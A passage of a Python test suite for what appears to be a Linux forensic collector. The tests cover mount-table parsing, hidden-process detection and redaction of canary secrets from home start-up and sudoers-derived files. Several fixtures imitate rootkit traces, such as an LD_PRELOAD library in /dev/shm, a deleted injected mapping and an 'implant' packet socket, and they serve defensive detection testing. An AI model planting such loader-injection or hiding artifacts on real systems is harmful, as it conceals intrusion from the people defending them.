        self.write(OWN_MOUNTS, b"")
        summary = records_named(self.run_processes(), "process_summary")[0]
        self.assertFalse(summary["mounts_complete"])

    def test_more_covered_processes_than_are_sent_is_said(self):
        self.fixture()
        points = [f"/proc/{pid}" for pid in (1, 2, 23, 31)]
        lines = "".join(f"{n} 23 8:1 /e {p} rw - ext4 x rw\n" for n, p in enumerate(points, 40))
        self.write(OWN_MOUNTS, (self.MOUNTS + lines).encode())
        for most, whole in ((4, True), (3, False)):
            with self.subTest(most=most):
                records = self.run_processes(MAX_PROCESSES=most)
                covered = [r for r in records_named(records, "process") if "covered" in r]
                self.assertEqual(len(covered), most)
                summary = records_named(records, "process_summary")[0]
                self.assertEqual(summary["mounts_complete"], whole)

    def test_a_table_of_mounts_out_of_time_is_said_and_the_rest_goes_on(self):
        self.fixture()
        self.write(OWN_MOUNTS, self.MOUNTS.encode())
        records = self.run_processes(MOUNTS_TIME_SHARE=0.0)
        summary = records_named(records, "process_summary")[0]
        self.assertFalse(summary["mounts_complete"])
        self.assertTrue(summary["listing_complete"])

    def system_mounts(self, *lines, **attributes):
        """The mounts in the system's places as (point, root, file system type), and the rest."""
        self.write(OWN_MOUNTS, (self.MOUNTS + "".join(line + "\n" for line in lines)).encode())
        records = self.run_processes(**attributes)
        sent = records_named(records, "system_mount")
        said = [(r["point"], r["root"], r["fstype"]) for r in sent if r["point"] != "/proc"]
        return said, sent, records_named(records, "process_summary")[0]

    def test_mounts_over_the_system_s_places_are_sent(self):
        self.fixture()
        said, sent, summary = self.system_mounts(
            "40 22 8:1 /var/tmp/.x /usr/lib/a\\040b rw - ext4 /dev/sda1 rw",
            "41 22 8:2 / /boot rw shared:1 - xfs /dev/sda2 rw",
            "42 22 8:1 /m /proc/modules rw - ext4 /dev/sda1 rw",
            "43 22 0:9 / /sys rw - sysfs sysfs rw",
            "44 43 0:8 / /sys/fs/cgroup rw - cgroup2 cgroup2 rw",
            "45 22 8:3 / /var rw - ext4 /dev/sda3 rw",  # holds the cron jobs
            "46 22 8:4 / /var/log rw - ext4 /dev/sda4 rw",
            "47 22 8:3 / /usrlocal rw - ext4 /dev/sda5 rw",
            "48 22 8:3 / /srv/etc rw - ext4 /dev/sda5 rw",
            "49 22 0:7 / /run/systemd/system rw - tmpfs tmpfs rw",
            "50 22 0:7 / /run/user/0 rw - tmpfs tmpfs rw",
            "51 43 8:1 /m /sys/devices/pci0/net/eth0/flags rw - ext4 /dev/sda1 rw",
            "52 43 0:6 / /sys/devices/virtual/powercap rw - tmpfs tmpfs rw",
            "53 43 0:5 / /sys/devices/system/cpu/online rw - fuse.lxcfs lxcfs rw",
            "54 46 0:7 / /var/log/journal rw - tmpfs tmpfs rw",
            "55 45 0:7 / /var/lib/systemd/linger rw - tmpfs tmpfs rw",
            "56 45 0:7 / /var/lib/dnf rw - tmpfs tmpfs rw",
            "57 45 0:7 / /var/lib/wtmpdb/wtmp.db rw - tmpfs tmpfs rw",
            "58 45 0:7 / /var/lib/lastlog rw - tmpfs tmpfs rw",
            "59 45 0:7 / /var/lib/mysql rw - tmpfs tmpfs rw",
        )
        self.assertEqual(
            [point for point, _, _ in said],
            ["/usr/lib/a b", "/boot", "/proc/modules", "/sys", "/var", "/var/log",
             "/run/systemd/system", "/sys/devices/pci0/net/eth0/flags", "/var/log/journal",
             "/var/lib/systemd/linger", "/var/lib/dnf", "/var/lib/wtmpdb/wtmp.db",
             "/var/lib/lastlog"],
        )  # fmt: skip
        self.assertEqual(
            next(r for r in sent if r["point"] == "/usr/lib/a b"),
            {"point": "/usr/lib/a b", "root": "/var/tmp/.x", "fstype": "ext4", "own": False,
             "loop": False, "auto": False, "mounts": 1},
        )  # fmt: skip
        self.assertTrue(summary["mounts_complete"] and summary["system_mounts_complete"])

    def test_which_mounts_are_a_disk_s_own_file_system(self):
        self.fixture()
        for device, root, rest, own in (
            ("8:2", "/", "ext4 /dev/sda2 rw", True),
            ("8:2", "/x", "ext4 /dev/sda2 rw", False),
            ("0:9", "/", "tmpfs tmpfs rw", False),
            ("0:9", "/", "zfs rpool/usr rw", True),
            ("7:3", "/", "ext4 /dev/loop3 rw", False),
            ("7:3", "/", "ext4 /dev/sdz1 rw", False),  # a loop device by another name
            ("0:9", "/", "btrfs /dev/loop3 rw", False),
            ("1:0", "/", "ext4 /dev/sdz1 rw", False),
            ("43:0", "/", "ext4 /dev/sdz1 rw", False),
            ("252:0", "/", "ext4 /dev/zram0 rw", False),
            ("0:9", "/@usr", "btrfs /dev/sda1 rw,subvolid=9,subvol=/@usr", True),
            ("0:9", "/@usr/x", "btrfs /dev/sda1 rw,subvolid=9,subvol=/@usr", False),
            ("8:2", "/@usr", "ext4 /dev/sda1 rw,subvol=/@usr", False),
        ):
            with self.subTest(device=device, root=root, rest=rest):
                _, sent, _ = self.system_mounts(f"40 22 {device} {root} /usr rw - {rest}")
                [usr] = [r for r in sent if r["point"] == "/usr"]
                self.assertIs(usr["own"], own)
                self.assertIs(usr["loop"], "loop" in rest or device == "7:3")

    def test_the_mount_that_is_seen_is_the_one_told(self):
        self.fixture()
        disk = "41 22 8:2 / /usr rw - xfs /dev/sda2 rw"
        for what, lines, told in (
            ("the last of two", [disk, "42 41 8:1 /x /usr rw - ext4 a rw"], [("/x", "ext4")]),
            # One made first elsewhere and then moved there keeps its earlier line.
            ("one moved on top", ["40 41 8:1 /x /usr rw - ext4 a rw", disk], [("/x", "ext4")]),
            ("a folder over itself", ["40 22 8:1 /usr /usr rw - ext4 a rw"], []),
            (
                "that over a false one",
                ["40 22 8:1 /x /usr rw - ext4 a rw", "41 40 8:1 /x /usr rw - ext4 a rw"],
                [("/x", "ext4")],
            ),
            ("another disk's", ["40 22 8:2 /usr /usr rw - ext4 a rw"], [("/usr", "ext4")]),
            # A parent that is covered too: nothing tells which of the two is seen.
            (
                "one in a covered folder",
                ["40 22 8:1 /x /usr rw - ext4 a rw", "41 99 8:1 /y /usr rw - ext4 a rw"],
                [("/x", "ext4"), ("/y", "ext4")],
            ),
        ):  # fmt: skip
            with self.subTest(what):
                said, _, _ = self.system_mounts(*lines)
                self.assertEqual(said, [("/usr", *t) for t in told])
        # Below the top of a disk, and for the kernel's own.
        said, _, _ = self.system_mounts(
            "40 22 8:3 /@/x /opt rw - ext4 a rw",
            "41 40 8:3 /@/x/app /opt/app ro - ext4 a rw",
            "42 23 0:22 /sys /proc/sys ro - proc proc rw",
        )
        self.assertEqual(said, [("/opt", "/@/x", "ext4")])

    def test_a_proc_or_sysfs_that_is_not_the_server_s_own_is_said(self):
        self.fixture()
        own_sys = "40 22 0:30 / /sys rw - sysfs sysfs rw"
        empty_sys = "40 22 0:31 / /sys rw - tmpfs tmpfs rw"
        for what, lines, others in (
            ("as it should be", [own_sys], []),
            # Real root made these on Ubuntu 24.04, 2026-12-31.
            (
                "the interfaces of a network namespace",
                [own_sys, "41 40 0:46 /class/net /sys/class/net rw - sysfs sysfs rw"],
                ["/sys/class/net"],
            ),
            (
                "only processes",
                ["41 23 0:47 / /proc rw - proc proc rw,subset=pid"],
                ["/proc"],
            ),
            ("all of it", [own_sys, "41 40 0:46 / /sys rw - sysfs sysfs rw"], ["/sys"]),
            ("a list", ["41 23 0:47 /modules /proc/modules rw - proc p rw"], ["/proc/modules"]),
            # A service's own proc, with its settings read-only.
            (
                "a service's",
                [
                    "41 23 0:47 / /proc rw - proc proc rw,hidepid=invisible",
                    "42 41 0:47 /sys /proc/sys ro - proc proc rw,hidepid=invisible",
                ],
                [],
            ),
            # systemd-nspawn's: nothing to compare its parts with.
            ("a container's", [empty_sys, "41 40 0:30 /class /sys/class ro - sysfs s rw"], []),
        ):
            with self.subTest(what):
                _, sent, _ = self.system_mounts(*lines)
                self.assertEqual([r["point"] for r in sent if r.get("other")], others)

    def test_the_table_of_mounts_is_held_open_from_the_start(self):
        """Something mounted over this process's folder later shows it no other table."""
        self.fixture()
        under = b"23 22 8:1 / %s rw - ext4 /dev/sda1 rw\n"
        root = b"22 1 8:1 / / rw - ext4 /dev/sda1 rw\n"
        self.write(OWN_MOUNTS, root + under % b"/usr/lib/real")
        collector = load_collector(self.root)
        collector._HeldTable.hold()
        os.rename(Path(self.root, "proc", str(os.getpid())), Path(self.root, "proc/real"))
        self.write(OWN_MOUNTS, b"22 1 8:1 / /false rw - ext4 /dev/sda1 rw\n")
        self.assertIn(("/usr/lib/real", "ext4"), collector.mount_table())
        system = {}
        self.assertTrue(collector.read_mounts(direct_run(collector)[0], {}, system))
        self.assertIn("/usr/lib/real", str(system))
        collector._HeldTable.release()
        collector._MOUNTS = None
        self.assertEqual(collector.mount_table(), [("/false", "ext4")])

    def test_a_mount_over_the_units_an_account_has_in_memory(self):
        collector = load_collector(self.root)
        own = "/run/user/1000/systemd"
        for point, seen in (
            (own, True),
            (own + "/user", True),
            ("/run/user/1000", False),  # every signed-in account has one
            ("/run/user/1000/doc", False),
            (own + "-other", False),
        ):
            self.assertIs(collector._touches(point), seen, point)
            self.assertIs(collector._in_places(point), seen, point)

    def test_a_table_of_mounts_that_is_not_this_process_s_is_not_trusted(self):
        collector = load_collector("/")
        collector._HeldTable.hold()
        try:
            run, _ = direct_run(collector)
            self.assertTrue(collector._HeldTable.own)
            self.assertTrue(collector.read_mounts(run, {}, {}))
        finally:
            collector._HeldTable.release()
        self.assertIsNone(collector._HeldTable.fd)
        with tempfile.NamedTemporaryFile() as elsewhere:
            self.assertFalse(collector._in_procfs(elsewhere.fileno()))
        for name, value in (
            ("_in_procfs", lambda fd: False),  # not the kernel's /proc
            ("_raw_path", lambda p: p.replace(str(os.getpid()), "1") if "/proc/" in p else p),
        ):
            collector = load_collector("/")
            setattr(collector, name, value)
            collector._HeldTable.hold()
            try:
                self.assertFalse(collector._HeldTable.own, name)
                self.assertFalse(collector.read_mounts(direct_run(collector)[0], {}, {}))
            finally:
                collector._HeldTable.release()

    def test_only_so_many_folders_left_are_named(self):
        collector = load_collector(self.root)
        collector.MAX_LEFT_MOUNTS = 2
        walk = collector.Walk(direct_run(collector)[0], "/etc/app")
        for name in "abc":
            walk._left_mount(name)
        self.assertEqual(walk.summary()["left_mounts"], ["a", "b"])

    def test_which_folders_left_are_in_the_system_s_places(self):
        self.write("data/opt/app/x", b"x")
        self.write("usr/lib/app/x", b"x")
        os.symlink("/data/opt", Path(self.root, "opt"))
        os.symlink("usr/lib", Path(self.root, "lib"))
        collector = load_collector(self.root)
        walk = collector.Walk(direct_run(collector)[0], "/")
        # A mount in /opt isn't in the kernel's table by that name here, and isn't sent.
        for name in ("/opt/app", "/lib/app", "/var", "/srv"):
            walk._left_mount(name)
        self.assertEqual(walk.left_mounts, ["/opt/app", "/lib/app", "/var", "/srv"])
        self.assertEqual(walk.summary()["left_system_mounts"], ["/usr/lib/app", "/var"])

    def test_a_drive_connected_when_it_is_used(self):
        self.fixture()
        idle = "40 22 0:50 / /boot/efi rw - autofs systemd-1 rw,direct"
        for lines, fstype, mounts in (
            ([idle], "autofs", 0),
            ([idle, "41 40 8:2 / /boot/efi rw - vfat /dev/sda2 rw"], "vfat", 1),
        ):
            _, sent, _ = self.system_mounts(*lines)
            [efi] = [r for r in sent if r["point"] == "/boot/efi"]
            self.assertEqual((efi["fstype"], efi["mounts"], efi["auto"]), (fstype, mounts, True))

    def test_more_system_mounts_than_are_looked_at_is_said(self):
        self.fixture()
        lines = [f"{n} 22 8:1 /x /usr/{n} rw - ext4 x rw" for n in range(40, 45)]
        for most, whole in ((6, True), (5, False), (3, False)):  # with /proc itself
            with self.subTest(most=most):
                said, _, summary = self.system_mounts(*lines, MAX_SYSTEM_MOUNTS=most)
                self.assertEqual(len(said), min(most, 5))
                self.assertIs(summary["system_mounts_complete"], whole)
                self.assertTrue(summary["mounts_complete"])
        _, _, summary = self.system_mounts(MOUNTS_TIME_SHARE=0.0)
        self.assertFalse(summary["system_mounts_complete"])

    def thread_entry(self, tid, tgid):
        # The kernel answers /proc/<tid> for a thread but never lists it.
        base = Path(self.root, "proc", str(tid))
        base.mkdir(parents=True)
        (base / "status").write_bytes(f"Name:\tw\nTgid:\t{tgid}\n".encode())

    def test_threads_are_not_hidden_processes(self):
        self.fixture()
        self.thread_entry(24, 23)  # listed as a task of 23
        self.thread_entry(25, 23)  # not even in 23's task list (started meanwhile)
        records = self.run_processes(hide=(24, 25))
        self.assertEqual(records_named(records, "hidden_process"), [])

    def test_a_process_started_after_the_listing_is_not_hidden(self):
        self.fixture()
        fake_process(self.root, 50, comm="new")
        records = self.run_processes(hide_first_time=(50,))
        self.assertEqual(records_named(records, "hidden_process"), [])

    def test_late_or_short_lived_processes_are_not_hidden(self):
        self.fixture()
        fake_process(self.root, 41, comm="late", start=2000000000)  # started after the listing
        records = self.run_processes(hide=(41,))
        self.assertEqual(records_named(records, "hidden_process"), [])

    def test_loader_variables_past_any_padding_and_injected_mappings(self):
        proc_fixture(self.root)
        fake_process(
            self.root,
            5,
            environ=b"PAD=" + b"x" * 300000 + b"\0LD_PRELOAD=/dev/shm/.h.so\0",
            maps=b"7f00-7f10 r-xp 0 08:01 12 /dev/shm/.h.so (deleted)\n"
            b"7f20-7f30 r-xp 0 08:01 13 /usr/lib/x86_64-linux-gnu/libc.so.6\n"
            b"7f40-7f50 rw-p 0 08:01 14 /tmp/data (deleted)\n",
        )
        records = self.run_processes()
        process = {r["pid"]: r for r in records_named(records, "process")}[5]
        self.assertEqual(process["loader_environment"], {"LD_PRELOAD": "/dev/shm/.h.so"})
        self.assertEqual(process["suspicious_mappings"], ["/dev/shm/.h.so (deleted)"])
        records = self.run_processes(ENVIRON_BYTES=1000)
        process = {r["pid"]: r for r in records_named(records, "process")}[5]
        self.assertTrue(process["environ_truncated"])

    def test_packet_sockets_and_other_network_namespaces(self):
        self.fixture()
        Path(self.root, "proc/net/packet").write_bytes(
            b"sk       RefCnt Type Proto  Iface R Rmem   User   Inode\n"
            b"ffff0001 3      3    0003   2     1 0      0      5151\n"
        )
        fake_process(self.root, 60, comm="implant", fds=("socket:[5151]",))
        base = fake_process(
            self.root, 61, comm="inbox", fds=("socket:[6161]",), netns="net:[4026532000]"
        )
        (base / "net").mkdir()
        (base / "net" / "tcp").write_bytes(
            b"  sl  local_address rem_address   st\n"
            b"   0: 0100007F:1F90 00000000:0000 0A 00000000:00000000 00:00000000 00000000"
            b"     0        0 6161 1\n"
        )
        records = self.run_processes(PID_MAX_LIMIT=8)
        sockets = {r["inode"]: r for r in records_named(records, "socket")}
        self.assertEqual((sockets["5151"]["protocol"], sockets["5151"]["pids"]), ("packet", [60]))
        self.assertEqual(sockets["6161"]["netns"], "net:[4026532000]")
        self.assertEqual(sockets["6161"]["pids"], [61])

    def test_a_blocked_memory_read_never_stalls_the_module(self):
        self.fixture()
        collector_read = {}

        def slow(absolute, limit=None, real=None):
            if absolute.endswith("/23/cmdline"):
                time.sleep(1.0)
            return real(absolute, limit) if limit is not None else real(absolute)

        collector = load_collector(self.root)
        real = collector.read_proc
        records = self.run_processes(
            BLOCKING_READ_SECONDS=0.1,
            read_proc=lambda absolute, limit=collector.PROC_READ_BYTES: slow(absolute, limit, real),
        )
        del collector_read
        process = {r["pid"]: r for r in records_named(records, "process")}[23]
        self.assertTrue(process["memory_reads_blocked"])
        self.assertEqual(records[-1]["modules"]["processes"]["status"], "ok")

    def test_open_files_are_capped(self):
        self.fixture()
        records = self.run_processes(MAX_FDS_EXAMINED=2)
        process = {r["pid"]: r for r in records_named(records, "process")}[23]
        self.assertTrue(process["fds_truncated"])

    def test_the_summary_is_written_even_when_time_runs_out(self):
        self.fixture()
        records = self.run_processes(module_seconds=1e-9)
        summary = records_named(records, "process_summary")
        self.assertEqual(len(summary), 1)
        self.assertFalse(summary[0]["listing_complete"])

    def test_the_probe_reaches_past_a_lowered_pid_max(self):
        self.fixture()  # pid_max says 64
        fake_process(self.root, 100, comm="above")
        records = self.run_processes(hide=(100,), PID_MAX_LIMIT=128)
        self.assertEqual([h["pid"] for h in records_named(records, "hidden_process")], [100])

    def test_links_onto_network_drives_are_still_read(self):
        self.fixture()
        fake_process(self.root, 70, exe="/nfs/home/x/implant")
        records = self.run_processes(
            has_risky_mounts=lambda: True,
            mount_risk=lambda target: "network_filesystem" if target.startswith("/nfs") else None,
        )
        process = {r["pid"]: r for r in records_named(records, "process")}[70]
        self.assertEqual(process["exe"], "/nfs/home/x/implant")

    def test_control_characters_never_part_a_label_from_its_secret(self):
        self.fixture()
        fake_process(self.root, 71, cmdline=b"app\0--token\rCanaryCarriageReturn\0")
        records = self.run_processes()
        self.assertNotIn("CanaryCarriageReturn", json.dumps(records))

    def test_truncated_socket_tables_are_reported(self):
        self.fixture()
        records = self.run_processes(SOCKET_TABLE_BYTES=200)
        self.assertTrue(records_named(records, "process_summary")[0]["sockets_truncated"])

    def test_an_unreadable_tcp_table_of_the_servers_own_is_reported(self):
        if os.geteuid() == 0:
            self.skipTest("root reads a file whatever its mode")
        self.fixture()
        table = Path(self.root, "proc/net/tcp")
        table.chmod(0)
        try:
            records = self.run_processes()
        finally:
            table.chmod(0o644)
        self.assertTrue(records_named(records, "process_summary")[0]["sockets_truncated"])
        # A table that isn't there (tcp6 with IPv6 off) holds nothing: not a gap.
        os.remove(os.path.join(self.root, "proc/net/tcp6"))
        records = self.run_processes()
        self.assertFalse(records_named(records, "process_summary")[0]["sockets_truncated"])

    def test_a_hidden_process_s_sockets_name_it(self):
        self.fixture()
        fake_process(self.root, 40, comm="hidden", fds=("socket:[4242]",))
        records = self.run_processes(hide=(40,))
        sockets = {r["inode"]: r for r in records_named(records, "socket")}
        self.assertIn(40, sockets["4242"]["pids"])

    def test_a_process_gone_mid_run_is_counted_not_an_error(self):
        self.fixture()
        shutil.rmtree(Path(self.root, "proc/31"))
        Path(self.root, "proc/31").mkdir()  # listed, but its files are gone
        records = self.run_processes()
        self.assertEqual(records_named(records, "process_summary")[0]["counts"]["gone"], 1)

    def test_address_parsing(self):
        address = load_collector(self.root)._address
        self.assertEqual(address("0100007F:0016"), ("127.0.0.1", 22))
        self.assertEqual(address("00000000000000000000000001000000:01BB"), ("::1", 443))


CANARIES = {
    "hash": "$6$CanarySalt$" + "H" * 86,
    "gecos": "CanaryGecosName",
    "history": "CanaryHistoryCommand",
    "option": "CanaryOptionSecret",
    "env": "CanaryEnvSecret",
    "comment": "CanaryCommentSecret",
    "sssd": "CanarySssdBindPassword",
    "private": "CanaryPrivateKeyBody",
    "log": "CanaryLogPassword",
    "pam": "CanaryPamSecret",
    "sudo": "CanarySudoSecret",
    "opasswd": "CanaryOldHash",
    "envname": "CanaryEnvNameTokenAbcdefghijklmnop12",  # makes ghp_ + 36 characters
    "atenv": "CanaryAtEnvironmentValue",
    "spool": "CanaryAtJobOutput",
    "crontab": "CanaryCrontabPassword",
    "unit": "CanaryUnitToken",
    "homestartup": "CanaryHomeStartupLine",
    "userunit": "CanaryUserUnitLine",
    "homeenv": "CanaryHomeEnvironmentValue",
    "btmp": "CanaryBtmpPass",
    "core": "CanaryCoreMemory",
    "typed": "CanaryTypedPass1",  # a bare password typed as a user name
    "tmpbody": "CanaryTmpFileBody",
    "tmpname": "CanaryTmpFileName",
    "proccmd": "CanaryProcCommand",
    "procenv": "CanaryProcEnvironment",
}


HOME_TEXT_PASSWD = (
    "root:x:0:0:root:/root:/bin/bash\n"
    "jch:x:1000:1000::/home/jch:/bin/bash\n"
    "amy:x:1001:1001::/home/amy:/bin/bash\n"
    "bob:x:1002:1002::/home/bob:/bin/bash\n"
    "carl:x:1003:1003::/home/carl:/bin/bash\n"
    "dina:x:1004:1004::/home/dina:/bin/bash\n"
)


class HomeTextTests(FixtureRoot):
    """The opt-in text of home start-up files and user units (policy §7)."""

    def setUp(self):
        super().setUp()
        self.write("etc/passwd", HOME_TEXT_PASSWD.encode())
        self.write("etc/group", b"sudo:x:27:jch\nops:x:500:carl\nstaff:x:50:amy\n")
        self.write(
            "etc/sudoers",
            b"Defaults env_reset\nroot ALL=(ALL) ALL\n@includedir /etc/sudoers.d\n",
        )
        self.write(
            "etc/sudoers.d/admins",
            b"User_Alias DBAS = dina, alice@corp.example\n"
            b"bob ALL=(ALL) NOPASSWD: ALL\n%ops ALL=/usr/bin/systemctl\n"
            b"DBAS ALL=(postgres) ALL\n!amy ALL=ALL\n",
        )
        for home in ("root", "home/jch", "home/amy", "home/bob", "home/carl", "home/dina"):
            self.write(f"{home}/.bashrc", f"# {home}\n".encode())
        for home in ("home/CORP/alice", "home/CORP/dave"):  # domain users: no local account
            self.write(f"{home}/.bashrc", f"# {home}\n".encode())
            Path(self.root, home, ".ssh").mkdir()

    def collect(self, home_text, modules=("startup",)):
        collector = load_collector(self.root)
        out = io.BytesIO()
        collector.main(settings(list(modules), home_text=home_text), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def bashrcs(self, records):
        return sorted(n for n in sources(records) if n.endswith("/.bashrc"))

    def test_off_sends_no_home_text(self):
        records = self.collect("off")
        self.assertEqual(self.bashrcs(records), [])
        self.assertEqual(records_named(records, "home_text"), [{"setting": "off", "homes": []}])

    def test_privileged_covers_root_admin_groups_and_sudoers_grantees(self):
        records = self.collect("privileged")
        self.assertEqual(
            self.bashrcs(records),
            [
                "/home/CORP/alice/.bashrc",  # alice@corp.example, by alias
                "/home/bob/.bashrc",  # named in a rule
                "/home/carl/.bashrc",  # member of %ops
                "/home/dina/.bashrc",  # in a User_Alias
                "/home/jch/.bashrc",  # sudo group
                "/root/.bashrc",
            ],
        )
        # amy is only negated, dave only has a home.
        self.assertEqual(records[-1]["modules"]["startup"]["status"], "ok")

    def test_all_covers_every_home(self):
        self.assertEqual(len(self.bashrcs(self.collect("all"))), 8)

    def test_sudoers_granting_everyone_covers_everyone(self):
        self.write("etc/sudoers.d/everyone", b"ALL ALL=(ALL) /usr/bin/id\n")
        self.assertEqual(len(self.bashrcs(self.collect("privileged"))), 8)

    def test_text_never_leaves_the_home_or_follows_hard_links(self):
        self.write("home/jch/.dotfiles/zshrc", b"alias ls=ls\n")
        os.symlink(".dotfiles/zshrc", Path(self.root, "home/jch/.zshrc"))
        self.write("opt/shared/profile", b"export SHARED=1\n")
        os.symlink("/opt/shared/profile", Path(self.root, "home/jch/.profile"))
        self.write("home/jch/notes", b"private\n")
        os.link(Path(self.root, "home/jch/notes"), Path(self.root, "home/jch/.zlogin"))
        records = self.collect("all")
        sent = sources(records)
        self.assertIn("/home/jch/.dotfiles/zshrc", sent)
        self.assertNotIn("/opt/shared/profile", sent)
        self.assertNotIn("/home/jch/notes", sent)
        self.assertNotIn("/home/jch/.zlogin", sent)
        reasons = {r["path"]: r["reason"] for r in records_named(records, "unreadable_file")}
        self.assertIn("outside the home", reasons["/opt/shared/profile"])
        home = {f["path"]: f for f in records_named(records, "home_startup_file")}
        self.assertIn("hard-linked", home["/home/jch/.zlogin"]["hash_skipped"])

    def test_environment_files_keep_names_and_evidence_values_only(self):
        self.write(
            "home/jch/.ssh/environment",
            b"# set by admin\nLD_PRELOAD=/tmp/.x.so\nAPI=CanaryEnv\n"
            b"export PATH=/tmp:/usr/bin\n!!\n",
        )
        records = self.collect("privileged")
        text = sources(records)["/home/jch/.ssh/environment"][1]
        self.assertEqual(
            text,
            b"# set by admin\nLD_PRELOAD=/tmp/.x.so\nAPI [collector: value withheld]\n"
            b"export PATH=/tmp:/usr/bin\n[collector: line withheld]\n",
        )

    def test_user_units_and_autostart_follow_the_setting(self):
        self.write("home/jch/.config/systemd/user/m.service", b"[Service]\nExecStart=/tmp/m\n")
        self.write("home/amy/.config/systemd/user/n.service", b"[Service]\nExecStart=/tmp/n\n")
        self.write("home/jch/.config/autostart/a.desktop", b"[Desktop Entry]\nExec=/tmp/a\n")
        records = self.collect("privileged", modules=("systemd", "startup"))
        sent = sources(records)
        self.assertIn("/home/jch/.config/systemd/user/m.service", sent)
        self.assertIn("/home/jch/.config/autostart/a.desktop", sent)
        self.assertNotIn("/home/amy/.config/systemd/user/n.service", sent)

    def test_hard_links_in_a_home_under_usr_are_never_read(self):
        # daemon's home is /usr/sbin, and "privileged" covers service
        # accounts: a hard link there gets no /usr package exception.
        with open(Path(self.root, "etc/passwd"), "a") as passwd:
            passwd.write("daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n")
        self.write("var/lib/secret", b"CanaryUsrHomeLink\n")
        Path(self.root, "usr/sbin").mkdir(parents=True)
        os.link(Path(self.root, "var/lib/secret"), Path(self.root, "usr/sbin/.profile"))
        collector = load_collector(self.root)
        collector.PACKAGE_OWNER_UID = os.getuid()  # as if root-owned
        out = io.BytesIO()
        collector.main(settings(["startup"], home_text="privileged"), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"CanaryUsrHomeLink", raw)
        self.assertIn(b'"/usr/sbin"', raw)  # the home was covered

    def test_broad_service_homes_never_open_other_homes(self):
        # Service accounts (covered by "privileged") can have "/" or a
        # directory holding other homes as their home.
        with open(Path(self.root, "etc/passwd"), "a") as passwd:
            passwd.write("nobody:x:65534:65534::/:/sbin/nologin\n")
            passwd.write("svc:x:999:999::/srv:/sbin/nologin\n")
            passwd.write("erin:x:1005:1005::/srv/erin:/bin/bash\n")
        self.write("srv/erin/.bashrc", b"CanaryErinStartup\n")
        os.symlink("/home/amy/.bashrc", Path(self.root, ".profile"))
        os.symlink("/srv/erin/.bashrc", Path(self.root, "srv/.profile"))
        records = self.collect("privileged")
        raw = json.dumps(records)
        self.assertNotIn("CanaryErinStartup", raw)
        self.assertNotIn("# home/amy", raw)
        covered = records_named(records, "home_text")[0]["homes"]
        self.assertIn("/srv", covered)
        self.assertNotIn("/", covered)
        # "/" as a home must not close every other home either.
        self.assertIn("/root/.bashrc", sources(records))
        self.assertIn("/home/jch/.bashrc", sources(records))
        reasons = {r["path"]: r["reason"] for r in records_named(records, "unreadable_file")}
        self.assertIn("another account's home", reasons["/srv/erin/.bashrc"])

    def test_domain_name_never_covers_a_local_namesake(self):
        with open(Path(self.root, "etc/passwd"), "a") as passwd:
            passwd.write("alice:x:1006:1006::/home/alice:/bin/bash\n")
        self.write("home/alice/.bashrc", b"# local alice\n")
        bashrcs = self.bashrcs(self.collect("privileged"))
        self.assertIn("/home/CORP/alice/.bashrc", bashrcs)  # alice@corp.example's home
        self.assertNotIn("/home/alice/.bashrc", bashrcs)  # an unrelated local alice

    def test_numeric_sudo_principals(self):
        with open(Path(self.root, "etc/passwd"), "a") as passwd:
            passwd.write("fay:x:1007:1007::/home/fay:/bin/bash\n")
            passwd.write("gus:x:1008:700::/home/gus:/bin/bash\n")
        self.write("etc/group", b"sudo:x:27:jch\nops:x:500:carl\nnum:x:700:\n")
        self.write("etc/sudoers.d/numeric", b"#1007 ALL=(ALL) ALL\n%#700 ALL=(ALL) ALL # ok\n")
        for user in ("fay", "gus"):
            self.write(f"home/{user}/.bashrc", f"# {user}\n".encode())
        bashrcs = self.bashrcs(self.collect("privileged"))
        self.assertIn("/home/fay/.bashrc", bashrcs)
        self.assertIn("/home/gus/.bashrc", bashrcs)

    def test_environment_files_are_filtered_however_reached(self):
        self.write("home/jch/.ssh/environment", b"API=CanaryEnvRoute\nLD_PRELOAD=/x.so\n")
        os.remove(Path(self.root, "home/jch/.bashrc"))
        os.symlink(".ssh/environment", Path(self.root, "home/jch/.bashrc"))
        Path(self.root, "home/jch/.config/systemd").mkdir(parents=True)
        os.symlink("../../.ssh", Path(self.root, "home/jch/.config/systemd/user"))
        records = self.collect("all", modules=("startup", "systemd"))
        raw = json.dumps(records)
        self.assertNotIn("CanaryEnvRoute", raw)
        self.assertIn("LD_PRELOAD=/x.so", raw)

    def test_linked_parent_directory_cannot_open_an_uncovered_home(self):
        self.write("home/amy/.ssh/rc", b"CanaryAmyRc\n")
        os.symlink("../amy/.ssh", Path(self.root, "home/jch/.ssh"))
        records = self.collect("privileged")
        self.assertNotIn("CanaryAmyRc", json.dumps(records))
        reasons = {r["path"]: r["reason"] for r in records_named(records, "unreadable_file")}
        self.assertIn("/home/amy/.ssh/rc", reasons)

    def test_a_covered_alias_never_opens_the_home_it_aliases(self):
        with open(Path(self.root, "etc/passwd"), "a") as passwd:
            passwd.write("svc:x:998:998::/srv/svc:/sbin/nologin\n")
        Path(self.root, "srv").mkdir()
        os.symlink("../home/amy", Path(self.root, "srv/svc"))
        records = self.collect("privileged")
        self.assertNotIn("# home/amy", json.dumps(records))

    def test_linked_environment_entry_points_are_still_filtered(self):
        self.write("home/jch/.config/env/ssh/environment", b"API=CanaryLinkedEnv\n")
        os.symlink(".config/env/ssh", Path(self.root, "home/jch/.ssh"))
        self.write("home/jch/.config/env/pam", b"TOKEN DEFAULT=CanaryPamEnv\n")
        os.symlink(".config/env/pam", Path(self.root, "home/jch/.pam_environment"))
        Path(self.root, "home/jch/.config/autostart").mkdir(parents=True)
        os.symlink("../env/ssh/environment", Path(self.root, "home/jch/.config/autostart/e"))
        records = self.collect("all")
        raw = json.dumps(records)
        self.assertNotIn("CanaryLinkedEnv", raw)
        self.assertNotIn("CanaryPamEnv", raw)
        self.assertIn("API [collector: value withheld]", raw)

    def test_quoted_sudo_principals(self):
        with open(Path(self.root, "etc/passwd"), "a") as passwd:
            passwd.write("hal:x:1009:1009::/home/hal:/bin/bash\n")
        self.write("home/hal/.bashrc", b"# hal\n")
        self.write("etc/sudoers.d/quoted", b'"hal" ALL=(ALL) ALL\n')
        self.assertIn("/home/hal/.bashrc", self.bashrcs(self.collect("privileged")))

    def test_domain_members_of_admin_groups_are_covered(self):
        self.write("etc/group", b"sudo:x:27:jch,dave@corp.example\nops:x:500:carl\n")
        self.assertIn("/home/CORP/dave/.bashrc", self.bashrcs(self.collect("privileged")))

